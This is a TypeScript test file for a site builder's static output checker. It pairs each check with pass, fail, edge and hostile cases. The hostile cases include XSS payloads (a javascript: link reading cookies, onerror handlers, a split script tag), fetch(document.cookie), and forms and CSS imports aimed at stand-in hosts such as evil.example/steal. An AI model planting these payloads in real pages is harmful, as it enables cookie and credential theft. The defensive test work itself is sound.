import {
  CHECK_IDS,
  VerificationReportSchema,
  type AppRuntime,
  type CheckId,
  type CheckResult,
  type KitCatalogue,
  type ProjectSpec,
  type SpecOp,
} from "@delegate/studio";
import { specHash } from "@delegate/studio/node";
import { createFakeAppRuntime, FAKE_CATALOGUE, sampleSpec } from "@delegate/studio/testing";
import { describe, expect, it } from "vitest";

import { STATIC_CHECK_IDS } from "./checks";
import {
  addFile,
  build,
  check,
  compile,
  datasetTable,
  editFile,
  editHome,
  injectIntoMain,
  textFile,
  trackerSpec,
  type Compiled,
} from "./testing/fixtures";

type Status = CheckResult["status"];
type Kind = "pass" | "fail" | "edge" | "hostile";

interface Case {
  id: CheckId;
  kind: Kind;
  name: string;
  make: () => Compiled;
  catalogue?: KitCatalogue;
  runtime?: AppRuntime | null;
  expect: Status;
  evidence?: RegExp;
  fixable?: boolean;
}

const landing = () => compile(sampleSpec());
const withOps = (ops: SpecOp[], base: ProjectSpec = sampleSpec()) => compile(build(base, ops));
const inject = (html: string) => injectIntoMain(landing(), html);
const swapSpec = (compiled: Compiled, spec: ProjectSpec): Compiled => ({ ...compiled, spec });

const heroSlots = (
  slots: Record<string, string>,
  source: "model" | "default" | "user" = "model",
): SpecOp => ({
  op: "set_slots",
  pageId: "home",
  blockId: "hero",
  slots: {
    headline: "Happy dogs in Leeds",
    ctaLabel: "Book a walk",
    ctaHref: "#contact",
    ...slots,
  },
  source,
});

const testimonials = (
  options: { source?: "model" | "user" | "default"; sample?: boolean; quote?: string } = {},
): SpecOp => ({
  op: "add_block",
  pageId: "home",
  block: {
    id: "quotes",
    type: "testimonials",
    variant: "cards",
    slots: {
      heading: "What owners say",
      items: [
        { quote: options.quote ?? "Bramble comes home tired and happy.", name: "A dog owner" },
      ],
    },
    source: options.source ?? "model",
    ...(options.sample === undefined ? {} : { sample: options.sample }),
  },
});

const contactFields = (fields: { label: string; type: string }[]): SpecOp => ({
  op: "set_slots",
  pageId: "home",
  blockId: "contact",
  slots: { heading: "Send a request", submitLabel: "Send request", fields },
  source: "model",
});

const requirements = (
  list: {
    id: string;
    kind: string;
    text: string;
    pageId?: string;
    blockId?: string;
    status?: string;
  }[],
): SpecOp =>
  ({
    op: "set_requirements",
    requirements: list.map((item) => ({ status: "planned", ...item })),
    unsupported: [],
  }) as SpecOp;

const notBuilt = (list: { feature: string; text: string }[]): SpecOp =>
  ({
    op: "set_requirements",
    requirements: [],
    unsupported: list.map((item) => ({ ...item, alternative: "A contact form instead" })),
  }) as SpecOp;

const describedPages = (description: string): Compiled => {
  const base = sampleSpec();
  return withOps(
    base.pages.map((page): SpecOp => ({ op: "update_page", pageId: page.id, description })),
    base,
  );
};

const samePageTitles = (count: number): Compiled => {
  const base = sampleSpec();
  const home = base.pages[0]?.title ?? "Home";
  return withOps(
    Array.from({ length: count - 1 }, (_, index): SpecOp => ({
      op: "add_page",
      page: {
        id: `copy-${String(index + 1)}`,
        path: `/copy-${String(index + 1)}`,
        title: home,
        showInNav: true,
      },
    })),
    base,
  );
};

const dropsRows: AppRuntime = {
  ...createFakeAppRuntime(),
  reduce: (state) => state,
};

const throwing: AppRuntime = {
  ...createFakeAppRuntime(),
  reduce: () => {
    throw new Error("reducer exploded");
  },
};

const trackerWith = (edit: (spec: ProjectSpec) => ProjectSpec): Compiled => {
  const compiled = compile(trackerSpec());
  return swapSpec(compiled, edit(compiled.spec));
};

const CASES: Case[] = [
  {
    id: "spec.valid",
    kind: "pass",
    name: "the sample landing page",
    make: landing,
    expect: "pass",
  },
  {
    id: "spec.valid",
    kind: "fail",
    name: "a model headline over its length",
    make: () => {
      const compiled = landing();
      const spec = structuredClone(compiled.spec);
      const hero = spec.pages[0]?.blocks[0];
      if (hero !== undefined) {
        hero.slots.headline = "Walks ".repeat(20);
        hero.source = "model";
      }
      return swapSpec(compiled, spec);
    },
    expect: "fail",
    evidence: /longer than 80/,
    fixable: true,
  },
  {
    id: "spec.valid",
    kind: "edge",
    name: "a spec built for a newer minor kit version",
    make: () => {
      const compiled = landing();
      return swapSpec(compiled, { ...compiled.spec, kitVersion: "0.4.0" });
    },
    expect: "pass",
  },
  {
    id: "spec.valid",
    kind: "hostile",
    name: "a javascript: button target in a code-filled slot",
    make: () => {
      const compiled = landing();
      const spec = structuredClone(compiled.spec);
      const hero = spec.pages[0]?.blocks[0];
      if (hero !== undefined) hero.slots.ctaHref = "javascript:alert(document.cookie)";
      return swapSpec(compiled, spec);
    },
    expect: "fail",
    evidence: /not an allowed link/,
    fixable: false,
  },

  { id: "compile.deterministic", kind: "pass", name: "the sample", make: landing, expect: "pass" },
  {
    id: "compile.deterministic",
    kind: "fail",
    name: "a page edited after the compile",
    make: () => {
      const compiled = landing();
      return {
        ...compiled,
        files: compiled.files.map((file) =>
          file.path === "index.html"
            ? { ...file, content: file.content.replace("Home", "Hacked") }
            : file,
        ),
      };
    },
    expect: "fail",
    evidence: /changed after the compile/,
  },
  {
    id: "compile.deterministic",
    kind: "edge",
    name: "an export compile with export-only files",
    make: () => compile(sampleSpec(), { target: "export" }),
    expect: "pass",
  },
  {
    id: "compile.deterministic",
    kind: "hostile",
    name: "files of another version presented with this spec",
    make: () =>
      swapSpec(landing(), build(sampleSpec(), [{ op: "set_meta", name: "Another project" }])),
    expect: "fail",
    evidence: /different version/,
  },

  { id: "compile.size", kind: "pass", name: "the sample", make: landing, expect: "pass" },
  {
    id: "compile.size",
    kind: "fail",
    name: "an output over 1.5 MB",
    make: () =>
      addFile(landing(), textFile("notes.txt", "text/plain; charset=utf-8", "x".repeat(1_600_000))),
    expect: "fail",
    evidence: /budget is 1.50 MB/,
  },
  {
    id: "compile.size",
    kind: "edge",
    name: "served pages just over 90% of the budget",
    make: () =>
      addFile(landing(), textFile("notes.txt", "text/plain; charset=utf-8", "x".repeat(1_460_000))),
    expect: "warn",
  },
  {
    id: "compile.size",
    kind: "hostile",
    name: "a manifest that under-reports the bytes",
    make: () => {
      const compiled = landing();
      return { ...compiled, manifest: { ...compiled.manifest, totalBytes: 10 } };
    },
    expect: "fail",
    evidence: /manifest records/,
  },

  { id: "html.wellformed", kind: "pass", name: "the sample", make: landing, expect: "pass" },
  {
    id: "html.wellformed",
    kind: "fail",
    name: "a section never closed",
    make: () => inject("<section><p>Walks</p>"),
    expect: "fail",
    evidence: /closes <section> before its own end tag/,
  },
  {
    id: "html.wellformed",
    kind: "edge",
    name: "void elements and self-closing SVG",
    make: () =>
      inject(
        '<p>One<br>two<wbr>three</p><svg viewBox="0 0 2 2" role="img" aria-label="dot"><title>dot</title><circle cx="1" cy="1" r="1"/></svg>',
      ),
    expect: "pass",
  },
  {
    id: "html.wellformed",
    kind: "hostile",
    name: "misnested tags, a repeated attribute and a duplicate id",
    make: () => inject('<b><i>x</b></i><p class="a" class="b">y</p><div id="hero"></div>'),
    expect: "fail",
    evidence: /closes|repeats|more than once/,
  },

  {
    id: "html.headings",
    kind: "pass",
    name: "an h1 to h3 outline",
    make: () => inject("<h1>Paws</h1><h2>Walks</h2><h3>Solo walks</h3><h2>Prices</h2>"),
    expect: "pass",
  },
  {
    id: "html.headings",
    kind: "fail",
    name: "an h1 followed by an h4",
    make: () => inject("<h1>Paws</h1><h4>Prices</h4>"),
    expect: "fail",
    evidence: /jumps from an h1 to an h4/,
  },
  {
    id: "html.headings",
    kind: "edge",
    name: "a page with no headings at all",
    make: landing,
    expect: "warn",
    evidence: /no top-level heading/,
  },
  {
    id: "html.headings",
    kind: "hostile",
    name: "two h1s and an empty heading",
    make: () => inject("<h1>Paws</h1><h1>Also paws</h1><h2> </h2>"),
    expect: "fail",
    evidence: /empty|2 top-level/,
  },

  { id: "html.landmarks", kind: "pass", name: "the sample", make: landing, expect: "pass" },
  {
    id: "html.landmarks",
    kind: "fail",
    name: "a page with no main",
    make: () =>
      editHome(landing(), (html) => html.replace("<main>", "<div>").replace("</main>", "</div>")),
    expect: "fail",
    evidence: /no <main>/,
  },
  {
    id: "html.landmarks",
    kind: "edge",
    name: "two unnamed navigation regions",
    make: () =>
      editHome(landing(), (html) =>
        html.replace(
          "<main>",
          '<nav><a href="#hero">Top</a></nav><nav><a href="#contact">Book</a></nav><main>',
        ),
      ),
    expect: "warn",
    evidence: /without names/,
  },
  {
    id: "html.landmarks",
    kind: "hostile",
    name: "a second main smuggled in with a role",
    make: () => inject('<div role="main">More</div>'),
    expect: "fail",
    evidence: /2 <main>/,
  },

  {
    id: "links.internal",
    kind: "pass",
    name: "the sample's anchor and assets",
    make: landing,
    expect: "pass",
  },
  {
    id: "links.internal",
    kind: "fail",
    name: "a link to a page that does not exist",
    make: () => inject('<a href="about/">About</a>'),
    expect: "fail",
    evidence: /does not exist/,
  },
  {
    id: "links.internal",
    kind: "edge",
    name: "links to #top and to the home file's section",
    make: () =>
      inject(
        '<a href="#top">Back to top</a><a href="index.html#contact">Book</a><a href="./">Home</a>',
      ),
    expect: "pass",
  },
  {
    id: "links.internal",
    kind: "hostile",
    name: "a root-absolute link and a button target with no section",
    make: () => {
      const compiled = injectIntoMain(landing(), '<a href="/admin">Admin</a>');
      const spec = structuredClone(compiled.spec);
      const hero = spec.pages[0]?.blocks[0];
      if (hero !== undefined) hero.slots.ctaHref = "#nowhere";
      return { ...compiled, spec };
    },
    expect: "fail",
    evidence: /starts with \/|no block/,
  },

  {
    id: "links.allowed",
    kind: "pass",
    name: "an https link",
    make: () => inject('<a href="https://maps.example.org/paws">Find us</a>'),
    expect: "pass",
  },
  {
    id: "links.allowed",
    kind: "fail",
    name: "a plain http link",
    make: () => inject('<a href="http://paws.example.org">Old site</a>'),
    expect: "fail",
    evidence: /scheme not allowed/,
  },
  {
    id: "links.allowed",
    kind: "edge",
    name: "mailto and tel links",
    make: () =>
      inject(
        '<a href="mailto:hello@paws.example.org">Mail</a><a href="tel:+44 113 496 0000">Call</a>',
      ),
    expect: "pass",
  },
  {
    id: "links.allowed",
    kind: "hostile",
    name: "credentials and an IP address in links",
    make: () =>
      inject(
        `<a href="https://${["visitor", "guess"].join(":")}@paws.example.org/">One</a><a href="https://203.0.113.7/login">Two</a>`,
      ),
    expect: "fail",
    evidence: /credentials in url|ip literal/,
  },

  {
    id: "a11y.labels",
    kind: "pass",
    name: "a labelled field",
    make: () =>
      inject(
        '<form><label for="n">Name</label><input id="n" name="name"><button>Send</button></form>',
      ),
    expect: "pass",
  },
  {
    id: "a11y.labels",
    kind: "fail",
    name: "a field with no label",
    make: () => inject('<form><input name="email"></form>'),
    expect: "fail",
    evidence: /has no label/,
  },
  {
    id: "a11y.labels",
    kind: "edge",
    name: "a wrapping label and an icon button with aria-label",
    make: () =>
      inject(
        '<form><label>Dog\'s name <input name="dog"></label><button aria-label="Send"></button></form>',
      ),
    expect: "pass",
  },
  {
    id: "a11y.labels",
    kind: "hostile",
    name: "a placeholder pretending to be a label and an empty link",
    make: () => inject('<form><input name="e" placeholder="Email"></form><a href="#contact"></a>'),
    expect: "fail",
    evidence: /placeholder|no words/,
  },

  {
    id: "a11y.alt-text",
    kind: "pass",
    name: "an image with alt text",
    make: () => inject('<img src="data:image/png;base64,iVBORw0KGgo=" alt="A spaniel on a lead">'),
    expect: "pass",
  },
  {
    id: "a11y.alt-text",
    kind: "fail",
    name: "an image without alt",
    make: () => inject('<img src="data:image/png;base64,iVBORw0KGgo=">'),
    expect: "fail",
    evidence: /no alt text/,
  },
  {
    id: "a11y.alt-text",
    kind: "edge",
    name: "a decorative image and a titled SVG chart",
    make: () =>
      inject(
        '<img src="data:image/png;base64,iVBORw0KGgo=" alt=""><svg role="img" viewBox="0 0 1 1"><title>Walks per week</title></svg>',
      ),
    expect: "pass",
  },
  {
    id: "a11y.alt-text",
    kind: "hostile",
    name: "a filename as alt and an untitled SVG image",
    make: () =>
      inject(
        '<img src="data:image/png;base64,iVBORw0KGgo=" alt="IMG_2041.jpg"><svg role="img" viewBox="0 0 1 1"></svg>',
      ),
    expect: "fail",
    evidence: /no title or label|describes the file/,
  },

  {
    id: "a11y.contrast",
    kind: "pass",
    name: "the declared theme minimum",
    make: landing,
    expect: "pass",
    evidence: /7:1/,
  },
  {
    id: "a11y.contrast",
    kind: "fail",
    name: "a theme stylesheet with grey on white",
    make: () =>
      editFile(
        landing(),
        "assets/kit.css",
        (css) => `${css}[data-theme="paper"]{--text:#999999;--bg:#ffffff}\n`,
      ),
    expect: "fail",
    evidence: /2\.85:1/,
  },
  {
    id: "a11y.contrast",
    kind: "edge",
    name: "a theme stylesheet with near-black on white",
    make: () =>
      editFile(
        landing(),
        "assets/kit.css",
        (css) => `${css}[data-theme=paper]{--color-text:#111;--color-bg:#fff}\n`,
      ),
    expect: "pass",
    evidence: /18\.\d+:1/,
  },
  {
    id: "a11y.contrast",
    kind: "hostile",
    name: "an inline style that overrides the theme with pale text",
    make: () => inject('<p style="color:#cccccc;background:#ffffff">Small print</p>'),
    expect: "fail",
    evidence: /1\.\d+:1 contrast/,
  },

  { id: "content.placeholders", kind: "pass", name: "the sample", make: landing, expect: "pass" },
  {
    id: "content.placeholders",
    kind: "fail",
    name: "lorem ipsum in a model headline",
    make: () => withOps([heroSlots({ headline: "Lorem ipsum dolor" })]),
    expect: "fail",
    evidence: /lorem ipsum/i,
    fixable: true,
  },
  {
    id: "content.placeholders",
    kind: "edge",
    name: "the word todo in ordinary prose",
    make: () => withOps([heroSlots({ subline: "A todo list for busy owners." })]),
    expect: "pass",
  },
  {
    id: "content.placeholders",
    kind: "hostile",
    name: "a template gap and a template variable",
    make: () => withOps([heroSlots({ headline: "[Insert business name] in {{city}}" })]),
    expect: "fail",
    evidence: /Insert business name|\{\{city\}\}/,
  },

  { id: "content.overflow", kind: "pass", name: "the sample", make: landing, expect: "pass" },
  {
    id: "content.overflow",
    kind: "fail",
    name: "an unbroken 44-character word in a model headline",
    make: () => withOps([heroSlots({ headline: "Supercalifragilisticexpialidociousdogwalking" })]),
    expect: "fail",
    evidence: /44-character word/,
    fixable: true,
  },
  {
    id: "content.overflow",
    kind: "edge",
    name: "a long address in body text",
    make: () =>
      withOps([
        heroSlots({
          subline:
            "Find the route at https://paws.example.org/routes/leeds/roundhay-park-loop-number-three",
        }),
      ]),
    expect: "pass",
  },
  {
    id: "content.overflow",
    kind: "hostile",
    name: "the visitor's own very long word",
    make: () =>
      withOps([heroSlots({ headline: "Pneumonoultramicroscopicsilicovolcanoconiosis" }, "user")]),
    expect: "warn",
    fixable: false,
  },

  {
    id: "content.sample-labelled",
    kind: "pass",
    name: "sample testimonials labelled",
    make: () => withOps([testimonials({ sample: true })]),
    expect: "pass",
  },
  {
    id: "content.sample-labelled",
    kind: "fail",
    name: "model testimonials not marked as sample",
    make: () => withOps([testimonials()]),
    expect: "fail",
    evidence: /not marked as sample/,
  },
  {
    id: "content.sample-labelled",
    kind: "edge",
    name: "the visitor's own testimonials",
    make: () => withOps([testimonials({ source: "user" })]),
    expect: "pass",
  },
  {
    id: "content.sample-labelled",
    kind: "hostile",
    name: "a sample flag in the spec that the page drops",
    make: () =>
      editHome(withOps([testimonials({ sample: true })]), (html) =>
        html.replace(' data-sample="true"', ""),
      ),
    expect: "fail",
    evidence: /does not label it/,
  },

  { id: "content.invented-proof", kind: "pass", name: "the sample", make: landing, expect: "pass" },
  {
    id: "content.invented-proof",
    kind: "fail",
    name: "a model-written customer count",
    make: () => withOps([heroSlots({ subline: "Trusted by 2,000 dog owners in Leeds." })]),
    expect: "fail",
    evidence: /Trusted by 2,000/,
    fixable: true,
  },
  {
    id: "content.invented-proof",
    kind: "edge",
    name: "the same claim inside labelled sample quotes",
    make: () =>
      withOps([testimonials({ sample: true, quote: "Five stars! Trusted by 2,000 dog owners." })]),
    expect: "pass",
  },
  {
    id: "content.invented-proof",
    kind: "hostile",
    name: "a star rating and an as-seen-on claim",
    make: () => withOps([heroSlots({ subline: "★★★★★ Rated 4.9/5, as seen on the telly." })]),
    expect: "fail",
    evidence: /claim nobody gave Delegate/,
  },

  { id: "content.claims-scope", kind: "pass", name: "the sample", make: landing, expect: "pass" },
  {
    id: "content.claims-scope",
    kind: "fail",
    name: "a button offering order status that was not built",
    make: () =>
      withOps([
        notBuilt([{ feature: "server-database", text: "Live order status data" }]),
        heroSlots({ ctaLabel: "Check order status" }),
      ]),
    expect: "fail",
    evidence: /"Live order status data" was not built/,
    fixable: true,
  },
  {
    id: "content.claims-scope",
    kind: "edge",
    name: "copy that talks about orders without offering accounts",
    make: () =>
      withOps([
        notBuilt([{ feature: "accounts", text: "Customer accounts" }]),
        heroSlots({ subline: "Ask us about your order and we reply within a day." }),
      ]),
    expect: "pass",
  },
  {
    id: "content.claims-scope",
    kind: "hostile",
    name: "the owner's own words offering a sign-in",
    make: () =>
      withOps([
        notBuilt([{ feature: "accounts", text: "Customer accounts" }]),
        heroSlots({ headline: "Sign in to your account" }, "user"),
      ]),
    expect: "warn",
    evidence: /Visitors may expect it to work/,
  },

  {
    id: "seo.meta",
    kind: "pass",
    name: "every page described",
    make: () => describedPages("Dog walks in Leeds for busy owners, booked by a short message."),
    expect: "pass",
  },
  {
    id: "seo.meta",
    kind: "fail",
    name: "a home page with no description",
    make: () =>
      editHome(describedPages("Dog walks in Leeds for busy owners, booked by message."), (html) =>
        html.replace(/<meta name="description"[^>]*>/, ""),
      ),
    expect: "warn",
    evidence: /no meta description/,
  },
  {
    id: "seo.meta",
    kind: "edge",
    name: "a description of exactly fifty characters",
    make: () => describedPages("Dog walks in Leeds, booked by one short message!!!"),
    expect: "pass",
  },
  {
    id: "seo.meta",
    kind: "hostile",
    name: "a blank description and a stripped link preview",
    make: () =>
      editHome(describedPages("Dog walks in Leeds for busy owners, booked by message."), (html) =>
        html
          .replace(
            /<meta name="description" content="[^"]*"/,
            '<meta name="description" content="   "',
          )
          .replace(/<meta property="og:title"[^>]*>/, ""),
      ),
    expect: "warn",
    evidence: /no meta description|no og:title/,
  },

  { id: "seo.titles-unique", kind: "pass", name: "the sample", make: landing, expect: "pass" },
  {
    id: "seo.titles-unique",
    kind: "fail",
    name: "two pages with one title",
    make: () => samePageTitles(2),
    expect: "warn",
    evidence: /has the same title as/,
  },
  {
    id: "seo.titles-unique",
    kind: "edge",
    name: "titles that differ only in letter case",
    make: () => {
      const base = sampleSpec();
      const home = base.pages[0]?.title ?? "Home";
      return withOps(
        [
          {
            op: "add_page",
            page: { id: "copy", path: "/copy", title: home.toUpperCase(), showInNav: true },
          },
        ],
        base,
      );
    },
    expect: "warn",
    evidence: /has the same title as/,
  },
  {
    id: "seo.titles-unique",
    kind: "hostile",
    name: "four pages sharing one title",
    make: () => samePageTitles(4),
    expect: "warn",
    evidence: /has the same title as/,
  },

  {
    id: "requirements.covered",
    kind: "pass",
    name: "the sample's hero and booking form",
    make: landing,
    expect: "pass",
    evidence: /You asked for a way to send a request: contact or booking form on \//,
  },
  {
    id: "requirements.covered",
    kind: "fail",
    name: "a pricing table nobody built",
    make: () =>
      withOps([requirements([{ id: "r-price", kind: "pricing", text: "Prices for each walk" }])]),
    expect: "fail",
    evidence: /no block on the site does this yet/,
  },
  {
    id: "requirements.covered",
    kind: "edge",
    name: "a request no block can prove",
    make: () => withOps([requirements([{ id: "r-x", kind: "other", text: "Feels friendly" }])]),
    expect: "warn",
  },
  {
    id: "requirements.covered",
    kind: "hostile",
    name: "a requirement marked met and pinned to a block that cannot meet it",
    make: () => {
      const compiled = landing();
      const spec = build(compiled.spec, [
        { op: "remove_block", pageId: "home", blockId: "contact" },
        heroSlots({ ctaHref: "#hero" }),
        requirements([
          {
            id: "r-form",
            kind: "booking",
            text: "Booking requests",
            pageId: "home",
            blockId: "hero",
            status: "met",
          },
        ]),
      ]);
      return compile(spec);
    },
    expect: "fail",
  },

  {
    id: "safety.executable-set",
    kind: "pass",
    name: "only the pinned kit runtime",
    make: landing,
    expect: "pass",
  },
  {
    id: "safety.executable-set",
    kind: "fail",
    name: "an inline script",
    make: () => inject("<script>alert(1)</script>"),
    expect: "fail",
    evidence: /inline <script>/,
  },
  {
    id: "safety.executable-set",
    kind: "edge",
    name: "inline JSON data",
    make: () => inject('<script type="application/json" id="rows">{"walks":3}</script>'),
    expect: "pass",
  },
  {
    id: "safety.executable-set",
    kind: "hostile",
    name: "a handler, a tag split to fool a scanner and an SVG style mutation",
    make: () =>
      inject(
        '<img src="data:image/png;base64,AA==" alt="" onerror="alert(1)"><scr<script>ipt>alert(2)</script><svg><style><img src=x onerror=alert(3)></style></svg>',
      ),
    expect: "fail",
    evidence: /handler|inline <script>/,
  },

  {
    id: "safety.no-remote-resources",
    kind: "pass",
    name: "local assets only",
    make: landing,
    expect: "pass",
  },
  {
    id: "safety.no-remote-resources",
    kind: "fail",
    name: "an image from a CDN",
    make: () => inject('<img src="https://cdn.example.com/dog.png" alt="Dog">'),
    expect: "fail",
    evidence: /cdn\.example\.com/,
  },
  {
    id: "safety.no-remote-resources",
    kind: "edge",
    name: "an inline data image",
    make: () => inject('<img src="data:image/png;base64,iVBORw0KGgo=" alt="Dot">'),
    expect: "pass",
  },
  {
    id: "safety.no-remote-resources",
    kind: "hostile",
    name: "a protocol-relative CSS import and a preconnect tracker",
    make: () =>
      editHome(
        editFile(
          landing(),
          "assets/kit.css",
          (css) => `@import url(//evil.example/x.css);\n${css}`,
        ),
        (html) =>
          html.replace("</head>", '<link rel="preconnect" href="https://tracker.example"></head>'),
      ),
    expect: "fail",
    evidence: /evil\.example|tracker\.example/,
  },

  {
    id: "safety.no-credential-fields",
    kind: "pass",
    name: "a name and e-mail booking form",
    make: landing,
    expect: "pass",
  },
  {
    id: "safety.no-credential-fields",
    kind: "fail",
    name: "a password field in the booking form",
    make: () =>
      withOps([
        contactFields([
          { label: "Name", type: "text" },
          { label: "Password", type: "text" },
        ]),
      ]),
    expect: "fail",
    evidence: /password/i,
    fixable: true,
  },
  {
    id: "safety.no-credential-fields",
    kind: "edge",
    name: "a question about password managers",
    make: () =>
      withOps([contactFields([{ label: "Which password manager do you use?", type: "text" }])]),
    expect: "pass",
  },
  {
    id: "safety.no-credential-fields",
    kind: "hostile",
    name: "a homoglyph password and a card autocomplete in the page",
    make: () =>
      inject(
        '<form><label for="p">Р а s s w о r d</label><input id="p" name="x1"><label for="c">Number</label><input id="c" autocomplete="cc-number"></form>',
      ),
    expect: "fail",
    evidence: /password|card/,
  },

  {
    id: "safety.no-external-form-action",
    kind: "pass",
    name: "a mailto form",
    make: () =>
      inject(
        '<form action="mailto:hello@paws.example.org"><label>Name <input name="n"></label></form>',
      ),
    expect: "pass",
  },
  {
    id: "safety.no-external-form-action",
    kind: "fail",
    name: "a form posting to another server",
    make: () =>
      inject(
        '<form action="https://collect.example/x"><label>Name <input name="n"></label></form>',
      ),
    expect: "fail",
    evidence: /collect\.example/,
  },
  {
    id: "safety.no-external-form-action",
    kind: "edge",
    name: "a form with no action",
    make: () => inject('<form><label>Name <input name="n"></label></form>'),
    expect: "pass",
  },
  {
    id: "safety.no-external-form-action",
    kind: "hostile",
    name: "a protocol-relative formaction and form markup in a slot",
    make: () =>
      injectIntoMain(
        withOps([heroSlots({ subline: '<form action="https://evil.example/c">' })]),
        '<form><button formaction="//evil.example/steal">Go</button></form>',
      ),
    expect: "fail",
    evidence: /evil\.example|form markup/,
  },

  {
    id: "app.references",
    kind: "pass",
    name: "the sample tracker",
    make: () => compile(trackerSpec()),
    expect: "pass",
  },
  {
    id: "app.references",
    kind: "fail",
    name: "an app block bound to a list that does not exist",
    make: () =>
      trackerWith((spec) => {
        const copy = structuredClone(spec);
        const block = copy.pages[0]?.blocks.find((candidate) => candidate.id === "habits");
        if (block !== undefined) block.slots.collection = "missing";
        return copy;
      }),
    expect: "fail",
    evidence: /does not exist/,
  },
  {
    id: "app.references",
    kind: "edge",
    name: "a site with no app blocks",
    make: landing,
    expect: "pass",
    evidence: /no app blocks/,
  },
  {
    id: "app.references",
    kind: "hostile",
    name: "a formula that is not one and a starting row of the wrong type",
    make: () =>
      trackerWith((spec) => {
        const copy = structuredClone(spec);
        const collection = copy.collections[0];
        if (collection !== undefined) {
          collection.fields = collection.fields.map((field) =>
            field.computed === undefined ? field : { ...field, computed: "fetch(document.cookie)" },
          );
          collection.seed = [{ name: "Walk", done: "yes" }];
        }
        return copy;
      }),
    expect: "fail",
    evidence: /cannot be worked out|should be a boolean/,
  },

  {
    id: "app.scenarios",
    kind: "pass",
    name: "the sample tracker with the fake runtime",
    make: () => compile(trackerSpec()),
    expect: "pass",
    evidence: /3 rows became 4/,
  },
  {
    id: "app.scenarios",
    kind: "fail",
    name: "a reducer that drops rows",
    make: () => compile(trackerSpec()),
    runtime: dropsRows,
    expect: "fail",
    evidence: /expected one more row, but 3 rows became 3/,
  },
  {
    id: "app.scenarios",
    kind: "edge",
    name: "no app runtime supplied",
    make: () => compile(trackerSpec()),
    runtime: null,
    expect: "skipped",
    evidence: /no app runtime was supplied/,
  },
  {
    id: "app.scenarios",
    kind: "hostile",
    name: "an app block that declares no scenario",
    make: () => compile(trackerSpec(), { catalogue: FAKE_CATALOGUE }),
    catalogue: FAKE_CATALOGUE,
    expect: "fail",
    evidence: /declares no behaviour/,
  },
  {
    id: "app.scenarios",
    kind: "hostile",
    name: "a reducer that throws",
    make: () => compile(trackerSpec()),
    runtime: throwing,
    expect: "fail",
    evidence: /stopped with an error/,
  },
];

const SEVERITY: Readonly<Record<Status, number>> = { fail: 3, warn: 2, skipped: 1, pass: 0 };

function worst(results: readonly CheckResult[]): Status {
  return results.reduce<Status>(
    (current, result) => (SEVERITY[result.status] > SEVERITY[current] ? result.status : current),
    "pass",
  );
}

describe("every static check", () => {
  it("has at least a pass, a fail, an edge and a hostile case", () => {
    for (const id of STATIC_CHECK_IDS) {
      const kinds = new Set(CASES.filter((entry) => entry.id === id).map((entry) => entry.kind));
      expect([...kinds].sort(), id).toEqual(["edge", "fail", "hostile", "pass"]);
    }
    expect(CHECK_IDS.filter((id) => !STATIC_CHECK_IDS.includes(id as never))).toEqual([
      "browser.console-errors",
      "browser.overflow",
      "browser.interactions",
    ]);
  });

  it.each(CASES.map((entry) => [`${entry.id} ${entry.kind}: ${entry.name}`, entry] as const))(
    "%s",
    (_name, entry) => {
      const compiled = entry.make();
      const report = check(compiled, {
        ...(entry.catalogue === undefined ? {} : { catalogue: entry.catalogue }),
        ...(entry.runtime === undefined ? {} : { runtime: entry.runtime }),
      });
      expect(VerificationReportSchema.safeParse(report).success).toBe(true);
      const results = report.results.filter((result) => result.id === entry.id);
      expect(results.length).toBeGreaterThan(0);
      const status = worst(results);
      expect(
        status,
        results.map((result) => `${result.status}: ${result.evidence}`).join("\n"),
      ).toBe(entry.expect);
      const relevant = results.filter((result) => result.status === entry.expect);
      if (entry.evidence !== undefined)
        expect(relevant.map((result) => result.evidence).join("\n")).toMatch(entry.evidence);
      if (entry.fixable !== undefined)
        expect(relevant.some((result) => result.fixable === entry.fixable)).toBe(true);
      for (const result of results) {
        expect(result.title.length).toBeGreaterThan(0);
        if (result.status === "pass" || result.status === "skipped")
          expect(result.fixable).toBe(false);
      }
      expect(report.gate).toBe(
        report.results.some((result) => result.status === "fail") ? "fail" : "pass",
      );
    },
  );
});

describe("the checker", () => {
  it("gives the same report for the same input", () => {
    const first = check(compile(trackerSpec()));
    const second = check(compile(trackerSpec()));
    expect(second).toEqual(first);
    expect(JSON.stringify(second)).toBe(JSON.stringify(first));
  });

  it("binds the report to the hashes of the compile it checked", () => {
    const compiled = landing();
    const report = check(compiled);
    expect(report.specHash).toBe(compiled.manifest.specHash);
    expect(report.specHash).toBe(specHash(compiled.spec));
    expect(report.outputHash).toBe(compiled.manifest.outputHash);
    expect(report.round).toBe(0);
  });

  it("names the page, block and slot a failure concerns and marks only re-fillable ones as fixable", () => {
    const report = check(withOps([heroSlots({ headline: "Lorem ipsum dolor" })]));
    const failure = report.results.find(
      (result) => result.id === "content.placeholders" && result.status === "fail",
    );
    expect(failure).toMatchObject({
      pageId: "home",
      blockId: "hero",
      slot: "headline",
      fixable: true,
    });
    const user = check(withOps([heroSlots({ headline: "Lorem ipsum dolor" }, "user")]));
    expect(
      user.results.find(
        (result) => result.id === "content.placeholders" && result.status === "fail",
      )?.fixable,
    ).toBe(false);
  });

  it("checks only the served files and scans dataset cells that reach the output", () => {
    const table = datasetTable(
      [
        { id: "week", label: "Week", type: "text" },
        { id: "walks", label: "Walks", type: "number" },
      ],
      [
        ["Week 1", 12],
        ["Lorem ipsum", 14],
      ],
    );
    const sha = "a".repeat(64);
    const spec = build(sampleSpec(), [
      {
        op: "set_dataset",
        dataset: {
          id: "walks",
          name: "Walks per week",
          blobSha256: sha,
          bytes: 200,
          rows: 2,
          columns: table.columns,
        },
      },
    ]);
    const compiled = compile(spec, { datasets: new Map([[sha, table]]) });
    const report = check(compiled);
    const placeholder = report.results.find(
      (result) => result.id === "content.placeholders" && result.status === "warn",
    );
    expect(placeholder?.evidence).toMatch(/Row 2 of the "Week" column/);
  });

  it("caps results and keeps the report valid when every block fails", () => {
    let spec = sampleSpec();
    const ops: SpecOp[] = [
      { op: "remove_block", pageId: "home", blockId: "contact" },
      heroSlots({ ctaHref: "#hero", headline: "Lorem ipsum" }),
    ];
    for (let page = 0; page < 3; page += 1) {
      ops.push({
        op: "add_page",
        page: {
          id: `p${String(page)}`,
          path: `/p${String(page)}`,
          title: `Page ${String(page)}`,
          showInNav: true,
        },
      });
      for (let block = 0; block < 12; block += 1)
        ops.push({
          op: "add_block",
          pageId: `p${String(page)}`,
          block: {
            id: `f${String(block)}`,
            type: "features",
            variant: "grid",
            slots: {
              heading: "Lorem ipsum",
              items: [
                { title: "TODO", body: "Lorem ipsum dolor sit amet" },
                { title: "TBD", body: "[insert copy]" },
              ],
            },
            source: "model",
          },
        });
    }
